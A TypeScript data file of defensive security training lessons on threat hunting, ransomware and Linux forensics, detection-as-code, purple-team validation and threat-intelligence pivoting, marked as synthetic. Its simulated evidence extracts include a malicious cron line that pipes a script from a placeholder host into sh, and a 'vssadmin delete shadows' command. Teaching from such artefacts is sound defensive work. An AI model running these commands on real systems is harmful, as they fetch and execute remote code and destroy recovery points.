// Batch D depth-2 lessons — SOC-301 / CLOUD-401 / DET-401 / CTI-401.
// Original synthetic training content. DET-401 receives its first
// depth module here; the other three tracks go deeper than Batch B.
import type { TrackLesson } from '../academy-types'

export const DEPTH2_SOC301_LESSONS: TrackLesson[] = [
 {
  "id": "d301-07",
  "title": "Hunt Engineering: Hypothesis, Telemetry Gaps and Negative Results",
  "mins": 32,
  "sections": [
   {
    "h": "Hypothesis before query",
    "md": "A hunt starts as a falsifiable statement: actor behaviour, expected telemetry, and what absence would mean. 'LOLBin downloads from finance hosts in 30 days' can be proven or refuted; 'look for evil' cannot. Write the hypothesis, data sources, time window and pivot plan before touching the SIEM, so results — including negatives — are interpretable."
   },
   {
    "h": "Telemetry coverage maths",
    "md": "Coverage is per-technique, not per-tool. Map each ATT&CK technique to the log source that would record it, retention, and field completeness. A hunt over 7 days of process data cannot refute a 60-day dwell. Record blind spots explicitly; a negative result inside a blind spot is no result at all."
   },
   {
    "h": "Negative results are findings",
    "md": "'No other host ran certutil -urlcache in 30 days across 4,200 endpoints' is a scoping finding that closes questions. Report the query, window, population and exclusions so another analyst can reproduce it. Hunts that only report hits teach the team nothing about prevalence or baseline."
   },
   {
    "h": "Pivot discipline",
    "md": "Each pivot must change a decision: host to identity, identity to mailbox rules, domain to certificate history. Stop when pivots stop changing scope, containment or detection. Document dead ends briefly — they prevent the next analyst repeating them during a live incident."
   },
   {
    "h": "From hunt to detection",
    "md": "A successful hunt becomes a detection candidate only after false-positive economics: expected daily volume, tuning fields, owner and review cadence. A hunt query that fired once on real evil but would fire 400 times a day on admins is a hunt, not a rule."
   }
  ],
  "tips": [
   "Hypothesis first, query second",
   "Map coverage per technique",
   "Report negatives with population",
   "Pivot only to change decisions"
  ],
  "objectives": [
   "Write falsifiable hunt hypotheses with telemetry expectations",
   "Quantify coverage and retention blind spots",
   "Report negative results reproducibly",
   "Apply pivot discipline under time pressure",
   "Convert hunts to detections with FP economics"
  ],
  "worked": {
   "scenario": "Finance host ran certutil download; scope unknown. Synthetic training data.",
   "steps": [
    {
     "action": "Hypothesis",
     "detail": "Certutil downloads estate-wide in 30 days would show in process telemetry."
    },
    {
     "action": "Hunt",
     "detail": "Fleet query returns one host; negative across 4,200 endpoints recorded."
    },
    {
     "action": "Convert",
     "detail": "Sigma rule proposed with parent-process tuning and FP estimate."
    }
   ],
   "verdict": "Scope closed by a reproducible negative; detection shipped with tuning."
  },
  "mistakes": [
   "Hunting without a hypothesis",
   "Treating no hits as proof of safety in a blind spot",
   "Shipping hunt queries as rules without FP maths"
  ],
  "practice": {
   "guided": "Write a hypothesis and negative-result report for a LOLBin hunt.",
   "challenge": "Estimate daily FP volume and defend rule vs hunt-only. Defend the verdict with evidence."
  },
  "takeaway": "Engineered hunts produce decisions even when they find nothing — that is the senior difference.",
  "intro": "Senior hunting is engineering: hypothesis, coverage, reproducible negatives and detection conversion, not heroic querying.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Hypothesis",
    "normal": "Falsifiable, telemetry named",
    "suspicious": "Vague 'find evil'",
    "note": "Write before querying"
   },
   {
    "context": "Negative",
    "normal": "Population, window, query stated",
    "suspicious": "'Nothing found'",
    "note": "Reproducible or it did not happen"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Coverage limits stated with every conclusion."
   }
  ],
  "evidence": [
   {
    "label": "Hunt record extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "hypothesis=certutil-download fleet=4200 window=30d hits=1 host=WS-FIN-014\ncoverage=process telemetry 30d, proxy 90d, dns 14d blind_spot=dns>14d",
    "proves": "One-host scope inside stated coverage.",
    "doesNotProve": "Absence outside retention or in unlogged techniques."
   }
  ],
  "interview": [
   "What makes a hypothesis falsifiable?",
   "How do you report a negative hunt?",
   "When does a hunt become a detection?"
  ],
  "refs": [
   {
    "label": "MITRE ATT&CK",
    "note": "Technique-to-telemetry mapping"
   },
   {
    "label": "Hunt maturity models",
    "note": "Coverage and repeatability"
   }
  ],
  "summary": {
   "keyPoints": [
    "Hypothesis before query",
    "Coverage is per-technique",
    "Negatives are findings",
    "FP economics gate detections"
   ],
   "next": "Next, ransomware DFIR timeline and recovery decisions."
  }
 },
 {
  "id": "d301-08",
  "title": "Ransomware DFIR: Encryption Timeline, Shadow Copies and Recovery Decisions",
  "mins": 34,
  "sections": [
   {
    "h": "Encryption timeline",
    "md": "Reconstruct first encryption from file-modification bursts, ransom-note drops, shadow-copy deletion (vssadmin, wbadmin, bcdedit), service stops and backup tampering. The gap between initial access and encryption is dwell; the gap between encryption start and detection is response latency. Both numbers belong in the report."
   },
   {
    "h": "Shadow copies and backups",
    "md": "Attackers delete shadow copies and hunt backup infrastructure before encrypting. Check VSS deletion events, backup job failures, immutable/air-gapped copies and restore-test history. 'We have backups' is not recovery evidence — a timed, successful restore test is."
   },
   {
    "h": "Scope before restore",
    "md": "Restoring into a still-compromised identity plane re-encrypts. Eradicate persistence, reset privileged credentials, and validate backup integrity (encryption can pre-date detonation in backups) before mass restore. Sequence: contain, scope, eradicate, restore in priority order."
   },
   {
    "h": "Negotiation and payment reality",
    "md": "Payment does not guarantee decryption, data deletion, or non-re-extortion, and may breach sanctions/policy. The analyst role is evidence: exfiltration proof, data sensitivity, downtime cost — decisions belong to executives, counsel and insurers with that evidence in hand."
   },
   {
    "h": "Recovery metrics",
    "md": "Report RTO/RPO achieved vs promised, data-loss window, and which systems returned in which order. Feed every gap — untested backups, flat network, shared admin — into detection and architecture backlogs with owners."
   }
  ],
  "tips": [
   "Timeline dwell and latency",
   "Restore tests beat backup claims",
   "Eradicate before restoring",
   "Evidence for executives, not payment advice"
  ],
  "objectives": [
   "Build an encryption timeline from host artefacts",
   "Assess shadow-copy and backup tampering",
   "Sequence eradication before restore",
   "Present exfiltration/downtime evidence for decisions",
   "Report recovery metrics honestly"
  ],
  "worked": {
   "scenario": "File server encrypted 03:12; notes on 40 hosts. Synthetic training data.",
   "steps": [
    {
     "action": "Timeline",
     "detail": "VSS deletion 02:58, encryption burst 03:12, detection 03:40."
    },
    {
     "action": "Scope",
     "detail": "Identity persistence found; privileged resets before restore."
    },
    {
     "action": "Recover",
     "detail": "Immutable backup restored, RPO 6h, RTO 11h reported."
    }
   ],
   "verdict": "Recovery sequenced after eradication; metrics reported without varnish."
  },
  "mistakes": [
   "Restoring before eradicating persistence",
   "Calling backups recovery without restore tests",
   "Advising payment as an analyst"
  ],
  "practice": {
   "guided": "Build the encryption timeline from the artefact extract, writing down each pivot and the evidence that justified it.",
   "challenge": "Decide restore order and defend it. Defend the verdict with evidence."
  },
  "takeaway": "Ransomware response is timeline, eradication and proven recovery — in that order.",
  "intro": "Ransomware DFIR joins host forensics to recovery decisions executives must make under pressure.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Backups",
    "normal": "Immutable, restore-tested",
    "suspicious": "Job success emails only",
    "note": "Test restores on a cadence"
   },
   {
    "context": "Timeline",
    "normal": "Dwell and latency separated",
    "suspicious": "Only detonation time",
    "note": "Both gaps drive fixes"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Exfil claims need data evidence."
   }
  ],
  "evidence": [
   {
    "label": "Ransomware artefact extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "vssadmin delete shadows 02:58 host=FS-01\nfile_mod_burst=18240 files 03:12 ransom_note=README-RESTORE.txt\nbackup=immutable copy 21:00 restore_test=passed 2026-12-20",
    "proves": "Encryption sequence and a tested recovery point.",
    "doesNotProve": "That exfiltration did or did not happen."
   }
  ],
  "interview": [
   "What proves recovery capability?",
   "Why eradicate before restore?",
   "What evidence do executives need?"
  ],
  "refs": [
   {
    "label": "CISA ransomware guidance",
    "note": "Prevention and response"
   },
   {
    "label": "NIST SP 800-184",
    "note": "Recovery planning"
   }
  ],
  "summary": {
   "keyPoints": [
    "Dwell vs latency",
    "VSS deletion precedes encryption",
    "Eradicate, then restore",
    "RTO/RPO reported honestly"
   ],
   "next": "Next, Linux DFIR persistence and audit trails."
  }
 },
 {
  "id": "d301-09",
  "title": "Linux DFIR: Journal, Auditd, Cron and SSH Persistence",
  "mins": 32,
  "sections": [
   {
    "h": "Journal and auth trail",
    "md": "systemd-journald, /var/log/auth.log (or secure), wtmp/btmp and last/lastb reconstruct logons, sudo use and service changes. Journal persistence and forwarding decide what survives reboot and attacker cleanup; check for journal gaps and rotated/deleted logs as anti-forensics signals."
   },
   {
    "h": "Auditd and execve",
    "md": "auditd execve rules record command execution with auid — the original login identity even after sudo/su. That auid chain is how you attribute root actions to a person. Without auditd, shell history is attacker-editable and often absent; say so in the report."
   },
   {
    "h": "Persistence catalogue",
    "md": "Cron (user, /etc/cron.d, anacron), systemd services/timers, SSH authorized_keys, shell profiles, LD_PRELOAD, PAM modules and modified binaries. Enumerate all of them on every scoped host; removing one cron job while an authorized_key remains is not eradication."
   },
   {
    "h": "SSH attack surface",
    "md": "Password spraying, key theft and agent forwarding abuse leave auth.log patterns: accepted publickey from new sources, failed bursts, and sessions without corresponding jump-host records. Correlate source, key fingerprint and account across the fleet."
   },
   {
    "h": "Triage order",
    "md": "Preserve volatile state (processes, connections, logged-in users), image or snapshot, then artefacts. On cloud VMs, snapshot before termination — termination destroys the evidence and the timeline with it."
   }
  ],
  "tips": [
   "auid attributes root actions",
   "Enumerate every persistence class",
   "Snapshot before terminate",
   "History files are not evidence"
  ],
  "objectives": [
   "Reconstruct Linux logons from journal/auth records",
   "Use auditd auid for attribution",
   "Enumerate cron/systemd/SSH persistence",
   "Hunt SSH abuse patterns fleet-wide",
   "Preserve volatile and disk evidence in order"
  ],
  "worked": {
   "scenario": "Linux jump host shows new cron job. Synthetic training data.",
   "steps": [
    {
     "action": "Trail",
     "detail": "auth.log: publickey accept from new IP, sudo to root."
    },
    {
     "action": "Persistence",
     "detail": "Cron + authorized_keys + systemd timer found."
    },
    {
     "action": "Eradicate",
     "detail": "All three removed, keys rotated, fleet hunt negative."
    }
   ],
   "verdict": "Three persistence mechanisms; removing one would have failed."
  },
  "mistakes": [
   "Trusting shell history",
   "Removing one persistence mechanism",
   "Terminating cloud VMs before snapshot"
  ],
  "practice": {
   "guided": "Enumerate persistence on the artefact extract host, writing down each pivot and the evidence that justified it.",
   "challenge": "Attribute the root actions. Defend the verdict with evidence."
  },
  "takeaway": "Linux DFIR is auid attribution plus a complete persistence catalogue — partial eradication is re-compromise.",
  "intro": "Linux hosts hide persistence in plain sight: cron, timers, keys and PAM. This lesson enumerates them all.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Attribution",
    "normal": "auditd auid chain",
    "suspicious": "Shell history",
    "note": "History is editable"
   },
   {
    "context": "Persistence",
    "normal": "All classes checked",
    "suspicious": "One cron removed",
    "note": "Catalogue or fail"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Gaps stated as anti-forensics signals."
   }
  ],
  "evidence": [
   {
    "label": "Linux artefact extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "auth.log Accepted publickey for deploy from 203.0.113.55 fingerprint=SHA256:abc\ncron /etc/cron.d/updater curl https://cdn-files.example/x | sh\nauthorized_keys new key comment=backup@laptop systemd timer=update-check.timer",
    "proves": "New SSH access plus three persistence mechanisms.",
    "doesNotProve": "Which human held the key."
   }
  ],
  "interview": [
   "What does auid prove?",
   "Name five Linux persistence classes.",
   "Why snapshot before terminate?"
  ],
  "refs": [
   {
    "label": "auditd documentation",
    "note": "Execve and auid"
   },
   {
    "label": "MITRE ATT&CK Linux",
    "note": "Persistence techniques"
   }
  ],
  "summary": {
   "keyPoints": [
    "Journal/auth trail",
    "auid attribution",
    "Persistence catalogue",
    "Snapshot first"
   ],
   "next": "Next track module: hunt, ransomware and Linux depth complete."
  }
 }
]

export const DEPTH2_CLOUD401_LESSONS: TrackLesson[] = [
]

export const DEPTH2_DET401_LESSONS: TrackLesson[] = [
 {
  "id": "ddet-01",
  "title": "Detection-as-Code: Sigma Lifecycle, Tests and CI Gates",
  "mins": 30,
  "sections": [
   {
    "h": "Rule as code",
    "md": "Detections live in Git with review, versioning and ownership like software. Every rule carries metadata: author, date, ATT&CK mapping, data source, false-positive notes and test evidence. A rule without an owner decays silently when telemetry changes."
   },
   {
    "h": "Test fixtures",
    "md": "Positive fixtures (attack events that must fire) and negative fixtures (benign lookalikes that must not) run in CI on every change. Sigma conversion to SPL/KQL/ES|QL is tested per backend — a rule that converts but changes semantics is a failed test."
   },
   {
    "h": "CI gates",
    "md": "Lint (schema, modifiers), unit tests (fixtures), coverage checks (technique mapping), and performance checks (query cost) gate merges. Breaking telemetry changes fail the build loudly instead of blinding the SOC quietly."
   },
   {
    "h": "Rollout and rollback",
    "md": "New rules deploy in audit/monitor mode, measure volume and FP rate, then promote to alerting. Rollback is one revert. Alerting on day one without volume data is how SOCs learn to ignore a rule forever."
   },
   {
    "h": "Lifecycle review",
    "md": "Quarterly review: fired? true positives? tuning debt? telemetry still present? Rules that never fire and cannot be tested are deleted or reworked — dead rules create false coverage maps."
   }
  ],
  "tips": [
   "Owner or decay",
   "Fixtures positive and negative",
   "CI gates merges",
   "Audit mode before alerting"
  ],
  "objectives": [
   "Structure Sigma rules with lifecycle metadata",
   "Build positive/negative test fixtures",
   "Design CI gates for detection repos",
   "Roll out via audit mode with metrics",
   "Review and retire dead rules"
  ],
  "worked": {
   "scenario": "New certutil rule ready. Synthetic training data.",
   "steps": [
    {
     "action": "Fixtures",
     "detail": "Attack event fires; admin certutil -verify does not."
    },
    {
     "action": "CI",
     "detail": "Conversion to SPL/KQL tested, cost checked."
    },
    {
     "action": "Rollout",
     "detail": "Audit mode 7 days, FP rate 2%, promoted."
    }
   ],
   "verdict": "Rule promoted on evidence, rollback ready."
  },
  "mistakes": [
   "Alerting day one without volume data",
   "No negative fixtures",
   "Ownerless rules"
  ],
  "practice": {
   "guided": "Write fixtures for the certutil rule, writing down each pivot and the evidence that justified it.",
   "challenge": "Design its rollout. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Detection-as-code is software engineering applied to adversary behaviour.",
  "intro": "Sigma rules deserve Git, tests, CI and lifecycle review — not wiki pages.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Testing",
    "normal": "Positive + negative fixtures",
    "suspicious": "Only attack sample",
    "note": "Precision proven"
   },
   {
    "context": "Rollout",
    "normal": "Audit mode, measured FP",
    "suspicious": "Alert immediately",
    "note": "Volume before paging"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Conversion semantics tested."
   }
  ],
  "evidence": [
   {
    "label": "Detection repo extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "rule=certutil-download owner=det-team attck=T1105\nfixtures positive=3 negative=5 backends=spl,kql ci=pass\naudit_mode=7d volume=14/day fp=2%",
    "proves": "Tested rule with measured rollout data.",
    "doesNotProve": "Future telemetry changes."
   }
  ],
  "interview": [
   "Positive vs negative fixtures?",
   "CI gates for detections?",
   "Why audit mode first?"
  ],
  "refs": [
   {
    "label": "Sigma specification",
    "note": "Rule format"
   },
   {
    "label": "Detection-as-code practice",
    "note": "Lifecycle"
   }
  ],
  "summary": {
   "keyPoints": [
    "Rule as code",
    "Fixtures",
    "CI gates",
    "Measured rollout"
   ],
   "next": "Next, telemetry engineering and cost."
  }
 },
 {
  "id": "ddet-03",
  "title": "Efficacy: Purple-Team Validation, False-Positive Economics and Tuning",
  "mins": 30,
  "sections": [
   {
    "h": "Atomic validation",
    "md": "Purple-team atomics (Atomic Red Team style) execute one technique safely and check telemetry, detection and alert routing end to end. A rule that fires in the SIEM but never reaches the queue has failed validation."
   },
   {
    "h": "Efficacy metrics",
    "md": "Measure detection rate per technique, time-to-detect, alert precision and analyst handling time. Coverage maps without efficacy numbers are marketing. Track regression: last quarter's detected technique must still detect after parser changes."
   },
   {
    "h": "FP economics",
    "md": "Every false positive costs analyst minutes and trust. Price rules: volume x handling time vs risk reduced. A rule costing 10 analyst-hours a week for low-severity noise gets tuned, demoted to hunt, or deleted — explicitly."
   },
   {
    "h": "Tuning discipline",
    "md": "Tune with narrow, signed, expiring exclusions; broad allowlists are attacker camouflage. Every exclusion carries owner, reason, expiry and the test fixture proving the attack still fires around it."
   },
   {
    "h": "Feedback loop",
    "md": "Analyst verdicts (TP/FP/BTP) feed tuning backlog weekly. Detection engineering without analyst feedback optimises for the lab, not the queue. Close the loop visibly so analysts keep labelling honestly."
   }
  ],
  "tips": [
   "Validate end to end",
   "Efficacy numbers, not maps",
   "Price false positives",
   "Exclusions expire"
  ],
  "objectives": [
   "Run atomic purple-team validation",
   "Measure efficacy and regression",
   "Price FP cost per rule",
   "Tune with expiring narrow exclusions",
   "Close analyst feedback loops"
  ],
  "worked": {
   "scenario": "Encoded-PowerShell rule validated. Synthetic training data.",
   "steps": [
    {
     "action": "Atomic",
     "detail": "Technique executed, alert reached queue in 4 min."
    },
    {
     "action": "Economics",
     "detail": "FP 3/week x 12 min — acceptable for severity."
    },
    {
     "action": "Tuning",
     "detail": "Build-server exclusion signed, 90-day expiry."
    }
   ],
   "verdict": "Efficacy proven end to end with priced FPs."
  },
  "mistakes": [
   "SIEM-only validation",
   "Broad permanent allowlists",
   "Ignoring analyst verdicts"
  ],
  "practice": {
   "guided": "Design an atomic test for one rule, writing down each pivot and the evidence that justified it.",
   "challenge": "Price its FPs. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Efficacy is measured in the queue, priced in analyst minutes.",
  "intro": "Purple-team validation and FP economics separate detection programmes from rule collections.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Validation",
    "normal": "Telemetry to queue end to end",
    "suspicious": "Rule fires in SIEM",
    "note": "Routing included"
   },
   {
    "context": "Tuning",
    "normal": "Narrow, expiring exclusions",
    "suspicious": "Permanent allowlists",
    "note": "Camouflage risk"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Regression tracked quarterly."
   }
  ],
  "evidence": [
   {
    "label": "Efficacy extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "atomic=T1059.001 encoded powershell detected=4min queue=yes\nrule volume=11/week tp=8 fp=3 handling=12min exclusion=build-server expiry=90d",
    "proves": "End-to-end detection with priced false positives.",
    "doesNotProve": "Coverage of other techniques."
   }
  ],
  "interview": [
   "Atomic validation scope?",
   "FP pricing formula?",
   "Exclusion discipline?"
  ],
  "refs": [
   {
    "label": "Atomic Red Team",
    "note": "Technique tests"
   },
   {
    "label": "Detection efficacy practice",
    "note": "Metrics"
   }
  ],
  "summary": {
   "keyPoints": [
    "Atomic validation",
    "Efficacy metrics",
    "FP economics",
    "Feedback loop"
   ],
   "next": "Detection depth complete: code, telemetry, efficacy."
  }
 }
]

export const DEPTH2_CTI401_LESSONS: TrackLesson[] = [
 {
  "id": "dcti-04",
  "title": "Infrastructure Pivoting: Certificates, DNS History and Clustering",
  "mins": 30,
  "sections": [
   {
    "h": "Pivot graph",
    "md": "Domains, IPs, certificates, registrant artefacts, analytics IDs and hosting patterns form a pivot graph. Strong pivots (unique certificate, rare registrant email) cluster tightly; weak pivots (shared hosting IP, public resolver) cluster innocents. Weight pivots by rarity."
   },
   {
    "h": "Certificate transparency",
    "md": "CT logs reveal subdomains and related certificates before use. Same SAN patterns, issuer timing and key reuse link infrastructure. Pre-registered lookalike domains in CT are early warning for phishing campaigns."
   },
   {
    "h": "Passive DNS history",
    "md": "Historical resolutions show infrastructure reuse across campaigns and fast-flux patterns. Current resolution alone misses rotated infrastructure; history with first/last seen and TTL behaviour tells the story."
   },
   {
    "h": "Clustering discipline",
    "md": "Clusters are hypotheses with confidence, not actor attribution. Shared tooling, bulletproof hosting and resold infrastructure blur boundaries. Label clusters by behaviour/infrastructure, merge/split as evidence changes, keep provenance per link."
   },
   {
    "h": "Operationalising pivots",
    "md": "New cluster infrastructure becomes hunt/block candidates with expiry and confidence. Feed back sightings: confirmed malicious use raises cluster confidence; benign explanation splits the cluster. Pivoting without feedback is graph art."
   }
  ],
  "tips": [
   "Weight pivots by rarity",
   "CT logs are early warning",
   "History beats current resolution",
   "Clusters are hypotheses"
  ],
  "objectives": [
   "Build weighted infrastructure pivot graphs",
   "Use certificate transparency for discovery",
   "Read passive DNS history",
   "Cluster with confidence and provenance",
   "Operationalise pivots with feedback"
  ],
  "worked": {
   "scenario": "Phishing domain pivots to 14 lookalikes. Synthetic training data.",
   "steps": [
    {
     "action": "Pivot",
     "detail": "Shared cert SAN pattern + registrant artefact."
    },
    {
     "action": "History",
     "detail": "Passive DNS shows rotation across 3 IPs."
    },
    {
     "action": "Feed",
     "detail": "Domains blocked with expiry; sightings requested."
    }
   ],
   "verdict": "Cluster operationalised with confidence and feedback."
  },
  "mistakes": [
   "Clustering on shared hosting IPs",
   "Attributing clusters to actors",
   "Pivoting without feedback"
  ],
  "practice": {
   "guided": "Weight the pivots in the extract, writing down each pivot and the evidence that justified it.",
   "challenge": "Decide block vs hunt. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Infrastructure pivoting is rarity-weighted graph reasoning with feedback.",
  "intro": "Certificates, passive DNS and clustering turn one domain into a campaign picture.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Pivots",
    "normal": "Rarity-weighted",
    "suspicious": "Shared IP = same actor",
    "note": "Weak pivots mislead"
   },
   {
    "context": "Clusters",
    "normal": "Hypotheses with confidence",
    "suspicious": "Attribution",
    "note": "Provenance per link"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Sightings update confidence."
   }
  ],
  "evidence": [
   {
    "label": "Pivot extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "domain=payroll-verify.example cert SAN pattern=payroll-*.example issuer timing=burst\npassive dns 3 IPs in 7d ttl=60 registrant artefact=rare\nshared hosting ip also hosts 400 benign domains",
    "proves": "Strong cert/registrant pivots, weak shared-IP pivot.",
    "doesNotProve": "Actor identity."
   }
  ],
  "interview": [
   "Strong vs weak pivots?",
   "CT log value?",
   "Cluster vs attribution?"
  ],
  "refs": [
   {
    "label": "Certificate transparency",
    "note": "CT logs"
   },
   {
    "label": "Passive DNS practice",
    "note": "History analysis"
   }
  ],
  "summary": {
   "keyPoints": [
    "Pivot graph",
    "CT early warning",
    "Passive DNS",
    "Clustering discipline"
   ],
   "next": "Next, ransomware ecosystem intelligence."
  }
 },
 {
  "id": "dcti-05",
  "title": "Ransomware Ecosystem: Affiliates, Leak Sites and Negotiation Intel Ethics",
  "mins": 30,
  "sections": [
   {
    "h": "Ransomware-as-a-service",
    "md": "Core groups provide encryptor, leak site and negotiation; affiliates breach and deploy. Same encryptor does not mean same affiliate, and affiliate rebranding breaks name-based tracking. Track TTPs, infrastructure and negotiation artefacts, not just brand."
   },
   {
    "h": "Leak-site intelligence",
    "md": "Leak sites signal exfiltration claims, victim naming and countdown pressure. Claims are marketing until data samples verify. Monitor for your sector, verify samples lawfully, and warn potential victims through proper channels."
   },
   {
    "h": "Initial access markets",
    "md": "Access brokers sell footholds (VPN, RDP, webshell) to affiliates. Broker listings precede ransomware by days/weeks — sector-level warning value. Handling stolen-data markets requires legal/ethical boundaries: observe, do not purchase victim data."
   },
   {
    "h": "Negotiation intel ethics",
    "md": "Negotiation transcripts reveal actor professionalism, decryption reliability and data-deletion honesty — from lawful sources (insurer/law-enforcement reporting, published research). Analysts do not negotiate, pay, or access victim data without authority."
   },
   {
    "h": "Defensive translation",
    "md": "Ecosystem intel becomes controls: patch edge devices brokers exploit, hunt affiliate TTPs, test backups against double extortion, prepare leak-response comms. Intel that does not change controls is true-crime reading."
   }
  ],
  "tips": [
   "Brand is not affiliate",
   "Leak claims need verification",
   "Brokers precede ransomware",
   "Observe lawfully, never purchase victim data"
  ],
  "objectives": [
   "Explain RaaS affiliate structure",
   "Assess leak-site claims critically",
   "Use access-broker signals for warning",
   "Apply legal/ethical boundaries",
   "Translate ecosystem intel into controls"
  ],
  "worked": {
   "scenario": "Leak site names a sector peer. Synthetic training data.",
   "steps": [
    {
     "action": "Verify",
     "detail": "Sample checked via lawful channel; claim credible."
    },
    {
     "action": "Warn",
     "detail": "Sector peers warned through ISAC, TLP respected."
    },
    {
     "action": "Controls",
     "detail": "Edge patching + backup tests prioritised."
    }
   ],
   "verdict": "Ecosystem intel converted to sector defence."
  },
  "mistakes": [
   "Equating encryptor brand with affiliate",
   "Treating leak claims as proof",
   "Purchasing victim data"
  ],
  "practice": {
   "guided": "Assess the leak claim in the extract, writing down each pivot and the evidence that justified it.",
   "challenge": "Translate to controls. Defend the verdict with evidence, then defend the conclusion against the strongest alternative explanation."
  },
  "takeaway": "Ecosystem intelligence earns its keep by changing controls before encryption.",
  "intro": "Affiliates, brokers and leak sites form an economy; defenders read it to act earlier.",
  "prereqs": [],
  "baseline": [
   {
    "context": "Attribution",
    "normal": "TTP/infrastructure based",
    "suspicious": "Brand based",
    "note": "Affiliates rebrand"
   },
   {
    "context": "Ethics",
    "normal": "Lawful observation only",
    "suspicious": "Buying victim data",
    "note": "Boundaries explicit"
   },
   {
    "context": "Evidence standard",
    "normal": "Corroborated across independent sources",
    "suspicious": "Single-source claim treated as proof",
    "note": "Leak claims verified."
   }
  ],
  "evidence": [
   {
    "label": "Ecosystem extract",
    "source": "Case extract (SIMULATED training data) — synthetic training data",
    "kind": "other",
    "content": "leak site claim victim=sector-peer countdown=72h sample=unverified\naccess broker listing vpn foothold sector=finance price=listed\nencryptor brand=X affiliate TTPs match prior cluster",
    "proves": "Claim plus broker signal requiring verification and warning.",
    "doesNotProve": "That data was truly exfiltrated."
   }
  ],
  "interview": [
   "RaaS structure?",
   "Leak claim verification?",
   "Ethical boundaries?"
  ],
  "refs": [
   {
    "label": "Ransomware ecosystem research",
    "note": "Affiliates and brokers"
   },
   {
    "label": "CISA guidance",
    "note": "Double extortion"
   }
  ],
  "summary": {
   "keyPoints": [
    "RaaS structure",
    "Leak-site intel",
    "Broker signals",
    "Defensive translation"
   ],
   "next": "CTI depth complete: analysis, pivoting, ecosystem."
  }
 }
]

